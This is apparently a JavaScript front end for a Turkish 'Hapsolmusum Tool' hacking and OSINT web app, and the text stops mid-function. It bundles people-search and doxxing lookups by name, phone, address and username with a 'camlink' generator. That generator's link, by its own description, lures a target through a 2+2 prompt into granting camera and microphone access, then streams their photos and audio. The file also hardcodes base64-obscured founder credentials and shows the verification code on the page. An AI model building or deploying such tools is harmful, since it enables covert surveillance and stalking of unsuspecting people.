/* ============================================================
   script.js — TAM DOSYA (v6.4 — HTML uyumlu, rate-limit fix)
   ============================================================ */

const $ = id => document.getElementById(id);

const state = {
  user: null,
  pending: null,
  resendTimer: null,
  proxies: [],
  smm: { category: '1', selected: null },
  game: {
    mode: 'ai',
    board: Array(9).fill(''),
    turn: 'X',
    myMark: 'X',
    active: false,
    room: null,
    topic: null,
    opponent: null,
    difficulty: 'hard',
    searching: false,
    searchTimer: null,
    isHost: false
  },
  mqtt: null,
  friends: [],
  requests: [],
  currentService: null,
  cam: { session: null, photoCount: 0, audioCount: 0 }
};

const FOUNDER = {
  email: atob('Y2NjcnV6Z2FyZXJiYXNAZ21haWwuY29t'),
  password: atob('cnV6Z2FyMTQ='),
  username: '8cu9',
  role: 'Yetkili Kurucu'
};

/* ============================================================
   YARDIMCILAR
   ============================================================ */
function esc(s) {
  return String(s).replace(/[&<>"']/g, c => ({
    '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'
  }[c]));
}

function fetchTimeout(url, options = {}, timeout = 10000) {
  const ctrl = new AbortController();
  const t = setTimeout(() => ctrl.abort(), timeout);
  return fetch(url, { ...options, signal: ctrl.signal }).finally(() => clearTimeout(t));
}

function makeCode(username) {
  const clean = (username || 'user').toLowerCase().replace(/[^a-z0-9]/g, '').slice(0, 8) || 'user';
  let h = 5381;
  const s = username || 'user';
  for (let i = 0; i < s.length; i++) h = ((h << 5) + h) + s.charCodeAt(i);
  return clean + '#' + (Math.abs(h) % 9000 + 1000);
}

function safeTopicCode(code) {
  return String(code || '').replace(/[^a-zA-Z0-9_]/g, '_');
}

function toast(msg) {
  let el = document.createElement('div');
  el.textContent = msg;
  el.style.cssText = 'position:fixed;left:50%;bottom:24px;transform:translateX(-50%);background:#0a0a0a;color:#fff;border:1px solid #E30A17;padding:10px 16px;border-radius:10px;z-index:99999;font-weight:600;font-size:13px;max-width:90%;text-align:center;box-shadow:0 8px 24px rgba(0,0,0,.8)';
  document.body.appendChild(el);
  setTimeout(() => el.remove(), 2600);
}

function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

/* ============================================================
   DB KATMANLARI
   ============================================================ */
const DB = {
  getUsers() { try { return JSON.parse(localStorage.getItem('hst_users') || '{}'); } catch { return {}; } },
  saveUsers(u) { localStorage.setItem('hst_users', JSON.stringify(u)); },
  getSession() { try { return JSON.parse(localStorage.getItem('hst_session') || 'null'); } catch { return null; } },
  setSession(s) { localStorage.setItem('hst_session', JSON.stringify(s)); },
  clearSession() { localStorage.removeItem('hst_session'); },
  getProxies() { try { return JSON.parse(localStorage.getItem('hst_proxies') || '[]'); } catch { return []; } },
  setProxies(p) { localStorage.setItem('hst_proxies', JSON.stringify(p)); },
  getSocial(email) {
    try { return JSON.parse(localStorage.getItem('hst_social') || '{}')[email] || { friends: [], requests: [] }; }
    catch { return { friends: [], requests: [] }; }
  },
  saveSocial(email, data) {
    try {
      const all = JSON.parse(localStorage.getItem('hst_social') || '{}');
      all[email] = data;
      localStorage.setItem('hst_social', JSON.stringify(all));
    } catch {}
  }
};

const HistoryDB = {
  get() { try { return JSON.parse(localStorage.getItem('hst_history') || '[]'); } catch { return []; } },
  set(arr) { localStorage.setItem('hst_history', JSON.stringify(arr)); },
  add(entry) { const a = this.get(); a.unshift({ ...entry, ts: Date.now() }); this.set(a.slice(0, 500)); },
  clear() { localStorage.removeItem('hst_history'); }
};

const LastUsersDB = {
  get() { try { return JSON.parse(localStorage.getItem('hst_last_users') || '[]'); } catch { return []; } },
  add(u) {
    const a = this.get().filter(x => x.email !== u.email);
    a.unshift({ email: u.email, username: u.username, ts: Date.now() });
    localStorage.setItem('hst_last_users', JSON.stringify(a.slice(0, 100)));
  }
};

/* ============================================================
   CAM SESSION
   ============================================================ */
function encodeCamSession(id) {
  const b64 = btoa('hst:' + id);
  return b64.replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/g, '');
}

function decodeCamSession(enc) {
  if (!enc) return null;
  try {
    let s = String(enc).replace(/-/g, '+').replace(/_/g, '/');
    while (s.length % 4) s += '=';
    const raw = atob(s);
    if (raw.indexOf('hst:') === 0) return raw.slice(4);
  } catch (e) {}
  if (/^[a-zA-Z0-9]+$/.test(enc)) return enc;
  return null;
}

/* ============================================================
   MEDIA DB
   ============================================================ */
const CamMediaDB = {
  open() {
    return new Promise((res, rej) => {
      const req = indexedDB.open('hst_cam_media', 1);
      req.onupgradeneeded = e => {
        const db = e.target.result;
        if (!db.objectStoreNames.contains('photos')) db.createObjectStore('photos', { keyPath: 'id' });
        if (!db.objectStoreNames.contains('audios')) db.createObjectStore('audios', { keyPath: 'id' });
      };
      req.onsuccess = () => res(req.result);
      req.onerror = () => rej(req.error);
    });
  },
  async savePhoto(id, dataUrl, ts) {
    const db = await this.open();
    return new Promise((res, rej) => {
      const tx = db.transaction('photos', 'readwrite');
      tx.objectStore('photos').put({ id, dataUrl, ts });
      tx.oncomplete = res;
      tx.onerror = () => rej(tx.error);
    });
  },
  async saveAudio(id, b64, ts) {
    const db = await this.open();
    return new Promise((res, rej) => {
      const tx = db.transaction('audios', 'readwrite');
      tx.objectStore('audios').put({ id, b64, ts });
      tx.oncomplete = res;
      tx.onerror = () => rej(tx.error);
    });
  },
  async getPhoto(id) {
    const db = await this.open();
    return new Promise((res, rej) => {
      const tx = db.transaction('photos', 'readonly');
      const req = tx.objectStore('photos').get(id);
      req.onsuccess = () => res(req.result || null);
      req.onerror = () => rej(req.error);
    });
  },
  async getAudio(id) {
    const db = await this.open();
    return new Promise((res, rej) => {
      const tx = db.transaction('audios', 'readonly');
      const req = tx.objectStore('audios').get(id);
      req.onsuccess = () => res(req.result || null);
      req.onerror = () => rej(req.error);
    });
  },
  async deleteAll() {
    const db = await this.open();
    return new Promise((res, rej) => {
      const tx = db.transaction(['photos', 'audios'], 'readwrite');
      tx.objectStore('photos').clear();
      tx.objectStore('audios').clear();
      tx.oncomplete = res;
      tx.onerror = () => rej(tx.error);
    });
  }
};

const MusicDB = {
  open() {
    return new Promise((res, rej) => {
      const req = indexedDB.open('hst_music_db', 1);
      req.onupgradeneeded = e => { e.target.result.createObjectStore('files'); };
      req.onsuccess = () => res(req.result);
      req.onerror = () => rej(req.error);
    });
  },
  async save(blob, name) {
    const db = await this.open();
    return new Promise((res, rej) => {
      const tx = db.transaction('files', 'readwrite');
      tx.objectStore('files').put({ blob, name }, 'track');
      tx.oncomplete = res;
      tx.onerror = () => rej(tx.error);
    });
  },
  async load() {
    const db = await this.open();
    return new Promise((res, rej) => {
      const tx = db.transaction('files', 'readonly');
      const req = tx.objectStore('files').get('track');
      req.onsuccess = () => res(req.result || null);
      req.onerror = () => rej(req.error);
    });
  }
};

/* ============================================================
   SMM
   ============================================================ */
const SMM_SERVICES = {};
for (let i = 1; i <= 78; i++) {
  SMM_SERVICES[String(i)] = { name: 'Servis ' + i, id: 'id-' + i, example: 'https://ornek.com/link' };
}

const SMM_CATEGORIES = {
  "1": { ad: "Instagram", keys: Array.from({length: 15}, (_, i) => String(i + 1)) },
  "2": { ad: "YouTube", keys: ["9","10","11","32","33","34"] },
  "3": { ad: "Twitter / X", keys: ["35","36","37","38","39"] },
  "4": { ad: "Facebook", keys: ["40","41","42","43","44","45"] },
  "5": { ad: "TikTok", keys: ["15","16","17","18","26","27","28","29","30","31"] },
  "6": { ad: "Telegram", keys: ["12","13","14","57","58","59","60","61","62","63","64"] },
  "7": { ad: "Spotify", keys: ["65","66","67","68","69","70","71","72","73","74","75","76","77","78"] },
  "8": { ad: "Twitch", keys: ["47","48","49"] },
  "9": { ad: "SoundCloud", keys: ["52","53","54","55","56"] },
  "10": { ad: "Snapchat", keys: ["50","51"] },
  "11": { ad: "LinkedIn", keys: ["46"] }
};

/* ============================================================
   DOM READY
   ============================================================ */
document.addEventListener('DOMContentLoaded', () => {
  const tryCapture = () => {
    const hash = location.hash || '';
    if (hash.startsWith('#c=')) {
      const session = decodeCamSession(hash.slice(3));
      if (session) { startCaptureMode(session); return true; }
      const ov = document.getElementById('captureOverlay');
      if (ov) {
        ov.style.display = 'flex';
        const loading = document.getElementById('captureLoading');
        if (loading) loading.style.display = 'none';
        const denied = document.getElementById('captureDenied');
        if (denied) {
          denied.style.display = 'flex';
          denied.innerHTML = '<p style="color:#111;font-size:14px;text-align:center;">Link geçersiz veya bozuk.<br>Lütfen size gönderilen linki tekrar açın.</p>';
        }
      }
      return true;
    }
    if (hash.startsWith('#cam=')) {
      startCaptureMode(hash.slice(5));
      return true;
    }
    return false;
  };

  if (tryCapture()) return;
  window.addEventListener('hashchange', () => { if (tryCapture()) return; });
  setTimeout(() => { tryCapture(); }, 100);

  bindTabs();
  bindEyes();
  bindAuth();
  bindOtp();
  bindMenu();
  bindLogout();
  bindMusic();
  bindPhotoModal();
  checkSession();
  initMQTT();
});

function bindTabs() {
  document.querySelectorAll('.tab-btn').forEach(btn => {
    btn.addEventListener('click', () => {
      document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
      document.querySelectorAll('.auth-form').forEach(f => f.classList.remove('active'));
      btn.classList.add('active');
      $(btn.dataset.tab + 'Form').classList.add('active');
    });
  });
}

function bindEyes() {
  document.querySelectorAll('.eye-btn').forEach(btn => {
    btn.addEventListener('click', () => {
      const inp = $(btn.dataset.target);
      if (!inp) return;
      inp.type = inp.type === 'password' ? 'text' : 'password';
      btn.textContent = inp.type === 'password' ? '👁' : '🙈';
    });
  });
}

function updateStrength() {
  const pw = $('regPassword').value;
  let s = 0;
  if (pw.length >= 6) s++;
  if (pw.length >= 10) s++;
  if (/[a-z]/.test(pw) && /[A-Z]/.test(pw)) s++;
  if (/\d/.test(pw)) s++;
  if (/[^a-zA-Z0-9]/.test(pw)) s++;
  const fill = $('strengthFill'), text = $('strengthText');
  fill.style.width = (s / 5) * 100 + '%';
  const colors = ['#ef4444','#f97316','#eab308','#22c55e','#10b981'];
  const labels = ['Çok Zayıf','Zayıf','Orta','Güçlü','Çok Güçlü'];
  fill.style.background = s ? colors[s - 1] : '#666';
  text.textContent = 'Şifre gücü: ' + (s ? labels[s - 1] : '-');
}

function bindAuth() {
  $('loginForm').addEventListener('submit', handleLogin);
  $('registerForm').addEventListener('submit', handleRegister);
  $('regPassword').addEventListener('input', updateStrength);
  $('verifyBtn').addEventListener('click', handleVerify);
  $('cancelVerify').addEventListener('click', closeVerify);
  $('resendCodeBtn').addEventListener('click', resendCode);
  $('copyCodeBtn').addEventListener('click', () => {
    const code = $('demoCode').textContent;
    if (navigator.clipboard) navigator.clipboard.writeText(code).then(() => toast('Kod kopyalandı: ' + code));
  });
  $('fillCodeBtn').addEventListener('click', () => {
    const code = $('demoCode').textContent.trim();
    if (code.length !== 6) return;
    const inputs = document.querySelectorAll('#otpInputs input');
    inputs.forEach((inp, i) => { inp.value = code[i] || ''; });
  });
}

function handleLogin(e) {
  e.preventDefault();
  const email = $('loginEmail').value.trim().toLowerCase();
  const pass = $('loginPassword').value;
  if (email === FOUNDER.email && pass === FOUNDER.password) {
    state.user = { ...FOUNDER, email, friendCode: makeCode(FOUNDER.username) };
    DB.setSession(state.user);
    LastUsersDB.add(state.user);
    enterApp();
    return;
  }
  const users = DB.getUsers();
  if (users[email] && users[email].banned) {
    alert('Bu hesap banlanmış!');
    return;
  }
  if (users[email] && users[email].password === pass && users[email].verified) {
    state.user = {
      email,
      username: users[email].username,
      role: users[email].role || 'Üye',
      friendCode: makeCode(users[email].username)
    };
    DB.setSession(state.user);
    LastUsersDB.add(state.user);
    enterApp();
    return;
  }
  alert('E-posta veya şifre hatalı!');
}

function handleRegister(e) {
  e.preventDefault();
  const email = $('regEmail').value.trim().toLowerCase();
  const username = $('regUsername').value.trim();
  const pass = $('regPassword').value;
  const confirm = $('regPasswordConfirm').value;
  if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) return alert('Geçerli bir e-posta gir!');
  if (username.length < 3) return alert('Kullanıcı adı en az 3 karakter olmalı!');
  if (pass !== confirm) return alert('Şifreler eşleşmiyor!');
  if (pass.length < 6) return alert('Şifre en az 6 karakter olmalı!');
  if (email === FOUNDER.email) return alert('Bu e-posta kullanılamaz!');
  const users = DB.getUsers();
  if (users[email]) return alert('Bu e-posta zaten kayıtlı!');
  const code = String(Math.floor(100000 + Math.random() * 900000));
  state.pending = { email, username, password: pass, code };
  $('demoCode').textContent = code;
  document.querySelectorAll('#otpInputs input').forEach(i => i.value = '');
  $('verifyModal').classList.add('active');
  startResendCooldown();
  sendEmailCode(email, username, code);
}

async function sendEmailCode(email, username, code) {
  const st = $('mailStatus');
  st.textContent = 'E-posta gönderimi deneniyor...';
  try {
    const res = await fetchTimeout('https://formsubmit.co/ajax/cccruzgarerbas@gmail.com', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Accept': 'application/json' },
      body: JSON.stringify({
        _subject: 'Hapsolmusum Tool Doğrulama Kodu: ' + code,
        Eposta: email,
        Kullanici: username,
        Kod: code,
        Mesaj: 'Doğrulama kodun: ' + code
      })
    }, 8000);
    if (res.ok) st.textContent = '✅ E-posta gönderildi. Aşağıdaki kod da geçerli.';
    else st.textContent = 'Kod hazır. Aşağıdaki kodu kullan.';
  } catch {
    st.textContent = 'Kod hazır. Aşağıdaki kodu kullan.';
  }
}

function startResendCooldown() {
  const btn = $('resendCodeBtn');
  let sec = 60;
  btn.disabled = true;
  btn.textContent = `Tekrar Gönder (${sec}s)`;
  clearInterval(state.resendTimer);
  state.resendTimer = setInterval(() => {
    sec--;
    btn.textContent = `Tekrar Gönder (${sec}s)`;
    if (sec <= 0) {
      clearInterval(state.resendTimer);
      btn.disabled = false;
      btn.textContent = 'Kodu Tekrar Gönder';
    }
  }, 1000);
}

async function resendCode() {
  if (!state.pending) return;
  const code = String(Math.floor(100000 + Math.random() * 900000));
  state.pending.code = code;
  $('demoCode').textContent = code;
  startResendCooldown();
  await sendEmailCode(state.pending.email, state.pending.username, code);
}

function bindOtp() {
  const inputs = document.querySelectorAll('#otpInputs input');
  inputs.forEach((inp, idx) => {
    inp.addEventListener('input', () => {
      inp.value = inp.value.replace(/\D/g, '');
      if (inp.value && idx < inputs.length - 1) inputs[idx + 1].focus();
    });
    inp.addEventListener('keydown', e => {
      if (e.key === 'Backspace' && !inp.value && idx > 0) inputs[idx - 1].focus();
    });
  });
}

function handleVerify() {
  if (!state.pending) return;
  const entered = Array.from(document.querySelectorAll('#otpInputs input')).map(i => i.value).join('');
  if (entered !== state.pending.code) return alert('Kod hatalı!');
  const users = DB.getUsers();
  users[state.pending.email] = {
    username: state.pending.username,
    password: state.pending.password,
    role: 'Üye',
    verified: true,
    createdAt: Date.now()
  };
  DB.saveUsers(users);
  state.user = {
    email: state.pending.email,
    username: state.pending.username,
    role: 'Üye',
    friendCode: makeCode(state.pending.username)
  };
  DB.setSession(state.user);
  LastUsersDB.add(state.user);
  state.pending = null;
  closeVerify();
  enterApp();
}

function closeVerify() {
  $('verifyModal').classList.remove('active');
  clearInterval(state.resendTimer);
  state.pending = null;
}

function enterApp() {
  $('authScreen').classList.add('hidden');
  $('appScreen').classList.add('active');
  $('welcomeText').textContent = `Hoş Geldiniz, ${state.user.username}`;
  $('menuUser').textContent = state.user.username;
  $('menuRole').textContent = state.user.role;
  $('menuFriendCode').textContent = state.user.friendCode;
  const social = DB.getSocial(state.user.email);
  state.friends = social.friends || [];
  state.requests = social.requests || [];
  subscribePersonalTopic();
  loadSavedMusic();
}

function checkSession() {
  const s = DB.getSession();
  if (s) {
    state.user = s;
    if (!s.friendCode) s.friendCode = makeCode(s.username);
    enterApp();
  }
}

function bindLogout() {
  $('logoutBtn').addEventListener('click', () => {
    DB.clearSession();
    location.reload();
  });
}

function bindMenu() {
  const menu = $('sideMenu'), backdrop = $('menuBackdrop');
  $('hamburger').addEventListener('click', () => {
    menu.classList.toggle('open');
    backdrop.classList.toggle('active');
  });
  backdrop.addEventListener('click', () => {
    menu.classList.remove('open');
    backdrop.classList.remove('active');
  });
  document.querySelectorAll('.menu-list li[data-service]').forEach(li => {
    li.addEventListener('click', () => {
      menu.classList.remove('open');
      backdrop.classList.remove('active');
      openService(li.dataset.service);
    });
  });
  $('copyFriendCode').addEventListener('click', () => {
    if (navigator.clipboard) navigator.clipboard.writeText(state.user.friendCode).then(() => toast('Arkadaş kodun kopyalandı!'));
  });
}

function bindPhotoModal() {
  const modal = $('photoModal');
  const close = $('photoModalClose');
  if (!modal) return;
  if (close) close.addEventListener('click', () => { modal.style.display = 'none'; });
  modal.addEventListener('click', e => {
    if (e.target.id === 'photoModal') modal.style.display = 'none';
  });
}

/* ============================================================
   SERVICES — 35 araç
   ============================================================ */
const SERVICES = {
  'smm': { title: '🚀 Hapsolmusum SMM', desc: '78 servis, 11 kategori.', run: openSMM },
  'camlink': { title: '📸 Kamera URL Oluşturucu', desc: 'Link üret. Hedef açtığında 2+2 sorusu, sonra kamera/mikrofon izni. 5 saniye boyunca fotoğraf/ses akar, sonra kapanır.', run: openCamLink },
  'games': { title: '🎮 Oyun Alanı (XOX Online)', desc: 'Bota karşı oyna, rakip bul veya oda koduyla arkadaşını davet et.', run: openGames },
  'friends': { title: '👥 Arkadaşlar & Davet', desc: 'Arkadaş kodu ile ekle, XOX oyununa davet gönder.', run: openFriends },
  'history': { title: '📜 Kayıtlı Mesajlar', desc: 'Bu cihazda kayıtlı fotoğraf, ses ve işlemler.', run: openHistory },
  'admin': { title: '🛡 Kurucu Panel', desc: 'Kullanıcı listesi, ban, son kullanan.', run: openAdmin },
  'proxy-fetch': { title: '🌐 Proxy Çek', desc: 'GitHub kaynaklarından HTTP/SOCKS proxy çeker.', run: svcProxyFetch },
  'proxy-check': { title: '✓ Proxy Listesi', desc: 'Kaydedilen proxy listesini görüntüle ve indir.', run: svcProxyList },
  'username-fast': { title: '👤 Username Check (Hızlı)', desc: '70+ platformda paralel hızlı kullanıcı adı araması.', input: true, placeholder: 'kullaniciadi', run: svcUsernameFast },
  'dns': { title: '🔍 DNS + WHOIS', desc: 'Domain DNS kayıtları ve WHOIS/RDAP bilgisi.', input: true, placeholder: 'ornek.com', run: svcDNS },
  'geoip': { title: '📍 IP Geolocation', desc: 'IP lokasyon, ISP, ASN ve harita linki.', input: true, placeholder: '8.8.8.8', run: svcGeoIP },
  'subdomain': { title: '🌳 Subdomain Enum', desc: 'Alt alan adlarını tarar (DoH).', input: true, placeholder: 'ornek.com', run: svcSubdomain },
  'portscan': { title: '🔌 Port Scanner', desc: 'HTTP/HTTPS port erişilebilirlik kontrolü.', input: true, placeholder: 'ornek.com', run: svcPortScan },
  'breach': { title: '📧 Email Breach', desc: 'HaveIBeenPwned breach kontrolü (API key opsiyonel).', input: true, placeholder: 'eposta@ornek.com', run: svcBreach },
  'ssl': { title: '🔒 SSL Certificate', desc: 'crt.sh üzerinden SSL sertifikaları.', input: true, placeholder: 'ornek.com', run: svcSSL },
  'wayback': { title: '📚 Wayback Machine', desc: 'Arşiv kayıtları.', input: true, placeholder: 'ornek.com', run: svcWayback },
  'url': { title: '🔗 URL Analyzer', desc: 'Sayfa başlığı, meta ve içerik analizi.', input: true, placeholder: 'https://ornek.com', run: svcURLAnalyze },
  'cve': { title: '⚠ CVE Search', desc: 'NVD CVE araması.', input: true, placeholder: 'apache', run: svcCVE },
  'security': { title: '🛡 Security Headers', desc: 'Güvenlik başlıkları ve HTML analizi.', input: true, placeholder: 'https://ornek.com', run: svcSecurity },
  'address': { title: '📍 Adres / Parsel OSINT', desc: 'Adres → koordinat, Google Maps, OpenStreetMap, çevre yapılar.', input: true, placeholder: 'İstanbul Kadıköy Moda Caddesi', run: svcAddressOSINT },
  'name': { title: '🔎 İsim Soyisim OSINT', desc: 'İsimden sosyal medya, PDF, iletişim bilgisi araması.', input: true, placeholder: 'Ahmet Yılmaz', run: svcNameOSINT },
  'phone': { title: '📞 Telefon OSINT', desc: 'Telefon numarası format analizi ve arama linkleri.', input: true, placeholder: '+905551234567', run: svcPhoneOSINT },
  'crypto': { title: '₿ Kripto Cüzdan OSINT', desc: 'Bitcoin / Ethereum cüzdan bakiye ve işlem geçmişi.', input: true, placeholder: '1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa', run: svcCryptoOSINT },
  '3d': { title: '🧊 3D Model Oluşturucu', desc: 'İngilizce prompt ile 3D model. three.ws/forge açılır.', input: true, placeholder: 'a red sports car, low poly', run: svc3DGenerator },
  'image-gen': { title: '🎨 Resim Oluşturucu', desc: 'Prompt\'a göre canvas tabanlı prosedürel resim çizer (API\'siz).', input: true, placeholder: 'gece dağ ev araba', run: svcImageGenerator },
  'email-accounts': { title: '📧 Email → Hesaplar', desc: 'Email hangi servislere kayıtlı (web arama).', input: true, placeholder: 'eposta@ornek.com', run: svcEmailAccounts },
  'gravatar': { title: '🖼 Gravatar Check', desc: 'Email için Gravatar profil resmi ve bilgisi.', input: true, placeholder: 'eposta@ornek.com', run: svcGravatar },
  'ip-asn': { title: '🌐 IP → ASN / BGP', desc: 'IP adresinin ASN, BGP prefix ve ağ sahibi.', input: true, placeholder: '8.8.8.8', run: svcIPASN },
  'reverse-dns': { title: '🔄 Reverse DNS', desc: 'IP → hostname (PTR kaydı).', input: true, placeholder: '8.8.8.8', run: svcReverseDNS },
  'tor-check': { title: '🧅 Tor Exit Check', desc: 'IP Tor exit node mu?', input: true, placeholder: '8.8.8.8', run: svcTorCheck },
  'disposable': { title: '🗑 Disposable Email', desc: 'Email geçici (disposable) mi?', input: true, placeholder: 'eposta@ornek.com', run: svcDisposable },
  'account-guide': { title: '📖 Hesap Kapatma Rehberi', desc: 'Instagram, Telegram, OnlyFans, Facebook, Twitter kapatma adımları.', input: true, placeholder: 'instagram', run: svcAccountGuide },
  'iban': { title: '🏦 IBAN Doğrulama', desc: 'IBAN format + MOD-97 checksum + ülke/banka kodu (API\'siz).', input: true, placeholder: 'TR330006100519786457841326', run: svcIBAN },
  'telegram-check': { title: '✈️ Telegram Kullanıcı Adı', desc: 't.me üzerinden kullanıcı adı kontrolü (API\'siz).', input: true, placeholder: 'Hapsoimusum', run: svcTelegramCheck },
  'site-clone': { title: '📋 Site Kaynak Kodu Çek', desc: 'HTML + CSS + JS linklerini çeker, HTML\'i indirir.', input: true, placeholder: 'https://ornek.com', run: svcSiteClone },
  'log-check': { title: '📊 HTTP Durum Kontrolü', desc: 'Sitenin HTTP durum kodunu ve header\'larını kontrol eder.', input: true, placeholder: 'https://ornek.com', run: svcLogCheck }
};

function openService(key) {
  const svc = SERVICES[key];
  if (!svc) { toast('Servis bulunamadı: ' + key); return; }
  state.currentService = key;
  const panel = $('servicePanel');
  panel.innerHTML = `
    <div class="service-title">${svc.title}</div>
    <div class="service-desc">${svc.desc}</div>
    ${svc.input ? `
      <form class="service-form" id="svcForm">
        <input type="text" id="svcInput" placeholder="${esc(svc.placeholder)}" required autocomplete="off">
        <button type="submit" id="svcRun">SORGULA</button>
      </form>` : ''}
    <div class="service-output" id="svcOutput">> Hazır...</div>
  `;
  if (svc.input) {
    $('svcForm').addEventListener('submit', async e => {
      e.preventDefault();
      const val = $('svcInput').value.trim();
      if (!val) return;
      const btn = $('svcRun');
      btn.disabled = true;
      btn.textContent = 'ÇALIŞIYOR...';
      $('svcOutput').innerHTML = '';
      try {
        await svc.run(val);
      } catch (err) {
        log('err', '✗ Hata: ' + err.message);
      } finally {
        btn.disabled = false;
        btn.textContent = 'SORGULA';
      }
    });
  } else {
    $('svcOutput').innerHTML = '';
    svc.run();
  }
}

function log(cls, msg) {
  const el = $('svcOutput');
  if (!el) return;
  const line = document.createElement('div');
  if (cls) line.className = cls;
  line.textContent = msg;
  el.appendChild(line);
  el.scrollTop = el.scrollHeight;
}

/* ============================================================
   USERNAME CHECKER — RATE LIMIT FIX
   ============================================================ */
const USER_PLATFORMS_V2 = {
  Instagram: 'https://www.instagram.com/{u}/',
  Facebook: 'https://www.facebook.com/{u}',
  Twitter: 'https://twitter.com/{u}',
  TikTok: 'https://www.tiktok.com/@{u}',
  Telegram: 'https://t.me/{u}',
  OnlyFans: 'https://onlyfans.com/{u}',
  Snapchat: 'https://www.snapchat.com/add/{u}',
  Reddit: 'https://www.reddit.com/user/{u}',
  Pinterest: 'https://www.pinterest.com/{u}',
  LinkedIn: 'https://www.linkedin.com/in/{u}',
  YouTube: 'https://www.youtube.com/@{u}',
  Twitch: 'https://www.twitch.tv/{u}',
  Threads: 'https://www.threads.net/@{u}',
  Bluesky: 'https://bsky.app/profile/{u}.bsky.social',
  Mastodon: 'https://mastodon.social/@{u}',
  VK: 'https://vk.com/{u}',
  GitHub: 'https://github.com/{u}',
  GitLab: 'https://gitlab.com/{u}',
  Bitbucket: 'https://bitbucket.org/{u}',
  CodePen: 'https://codepen.io/{u}',
  Replit: 'https://replit.com/@{u}',
  npm: 'https://www.npmjs.com/~{u}',
  PyPI: 'https://pypi.org/user/{u}',
  Docker: 'https://hub.docker.com/u/{u}',
  HuggingFace: 'https://huggingface.co/{u}',
  Kaggle: 'https://www.kaggle.com/{u}',
  LeetCode: 'https://leetcode.com/{u}',
  HackerRank: 'https://www.hackerrank.com/{u}',
  Codeforces: 'https://codeforces.com/profile/{u}',
  'Dev.to': 'https://dev.to/{u}',
  Hashnode: 'https://hashnode.com/@{u}',
  Spotify: 'https://open.spotify.com/user/{u}',
  SoundCloud: 'https://soundcloud.com/{u}',
  Mixcloud: 'https://www.mixcloud.com/{u}',
  LastFM: 'https://www.last.fm/user/{u}',
  Vimeo: 'https://vimeo.com/{u}',
  Dribbble: 'https://dribbble.com/{u}',
  Behance: 'https://www.behance.net/{u}',
  Flickr: 'https://www.flickr.com/people/{u}',
  DeviantArt: 'https://www.deviantart.com/{u}',
  Medium: 'https://medium.com/@{u}',
  Substack: 'https://{u}.substack.com',
  Patreon: 'https://www.patreon.com/{u}',
  KoFi: 'https://ko-fi.com/{u}',
  BuyMeACoffee: 'https://www.buymeacoffee.com/{u}',
  ProductHunt: 'https://www.producthunt.com/@{u}',
  Quora: 'https://www.quora.com/profile/{u}',
  Goodreads: 'https://www.goodreads.com/{u}',
  Letterboxd: 'https://letterboxd.com/{u}',
  MyAnimeList: 'https://myanimelist.net/profile/{u}',
  AniList: 'https://anilist.co/user/{u}',
  HackTheBox: 'https://www.hackthebox.com/profile/{u}',
  TryHackMe: 'https://tryhackme.com/p/{u}',
  Keybase: 'https://keybase.io/{u}',
  Pastebin: 'https://pastebin.com/u/{u}',
  HackerNews: 'https://news.ycombinator.com/user?id={u}',
  Archive: 'https://archive.org/details/@{u}',
  Gravatar: 'https://gravatar.com/{u}',
  Steam: 'https://steamcommunity.com/id/{u}',
  Roblox: 'https://www.roblox.com/users/profile?username={u}',
  Minecraft: 'https://namemc.com/profile/{u}',
  Fiverr: 'https://www.fiverr.com/{u}',
  Upwork: 'https://www.upwork.com/freelancers/{u}',
  WordPress: 'https://{u}.wordpress.com',
  Blogger: 'https://{u}.blogspot.com',
  Tumblr: 'https://{u}.tumblr.com',
  Wix: 'https://{u}.wixsite.com',
  Weebly: 'https://{u}.weebly.com',
  Weibo: 'https://weibo.com/{u}'
};

async function svcUsernameFast(username) {
  const entries = Object.entries(USER_PLATFORMS_V2);
  log('info', `'${username}' ${entries.length} platformda taranıyor (rate-limit korumalı)...`);
  const found = [];
  let done = 0;

  async function checkOne(name, tpl) {
    const url = tpl.replace('{u}', encodeURIComponent(username));
    try {
      const r = 'https://api.codetabs.com/v1/proxy?quest=' + encodeURIComponent(url);
      const ctrl = new AbortController();
      const t = setTimeout(() => ctrl.abort(), 5000);
      const res = await fetch(r, { signal: ctrl.signal });
      clearTimeout(t);
      if (res.ok) {
        const text = await res.text();
        const low = text.toLowerCase();
        const notFound = [
          'not found', '404', 'does not exist', 'no user',
          'account not found', 'sayfa bulunamadı', 'hesap bulunamadı',
          'page not found', "this account doesn't exist", "sorry, this page isn't available"
        ];
        const is404 = notFound.some(w => low.includes(w));
        if (!is404 && text.length > 300) {
          found.push({ name, url });
          log('ok', `✓ ${name}: ${url}`);
        }
      }
    } catch {}
  }

  const queue = [...entries];
  async function worker() {
    while (queue.length) {
      const [name, tpl] = queue.shift();
      await checkOne(name, tpl);
      await sleep(150);
      done++;
      if (done % 10 === 0) log('dim', `... ${done}/${entries.length}`);
    }
  }

  await Promise.all(Array.from({ length: 4 }, worker));
  log('ok', '══════════════════════════');
  log('ok', `Bulunan: ${found.length}/${entries.length}`);
  found.sort((a, b) => a.name.localeCompare(b.name)).forEach(l => {
    const div = document.createElement('div');
    div.innerHTML = `${esc(l.name)}: <a href="${esc(l.url)}" target="_blank" rel="noopener" style="color:#60a5fa;">${esc(l.url)}</a>`;
    $('svcOutput').appendChild(div);
  });
}

/* ============================================================
   ADRES OSINT
   ============================================================ */
async function svcAddressOSINT(address) {
  log('info', `> "${address}" adresi aranıyor...`);
  try {
    const res = await fetchTimeout(
      `https://nominatim.openstreetmap.org/search?format=json&q=${encodeURIComponent(address)}&limit=3`,
      { headers: { 'User-Agent': 'HapsolmusumTool/6.0' } },
      8000
    );
    const data = await res.json();
    if (!data.length) { log('warn', 'Adres bulunamadı.'); return; }
    data.forEach((d, i) => {
      log('ok', `Sonuç ${i + 1}: ${d.display_name}`);
      log('', `  Lat/Lon: ${d.lat}, ${d.lon}`);
      log('', `  Tür: ${d.type || '-'}`);
      const mapsUrl = `https://www.google.com/maps?q=${d.lat},${d.lon}`;
      const osmUrl = `https://www.openstreetmap.org/?mlat=${d.lat}&mlon=${d.lon}#map=18/${d.lat}/${d.lon}`;
      const div = document.createElement('div');
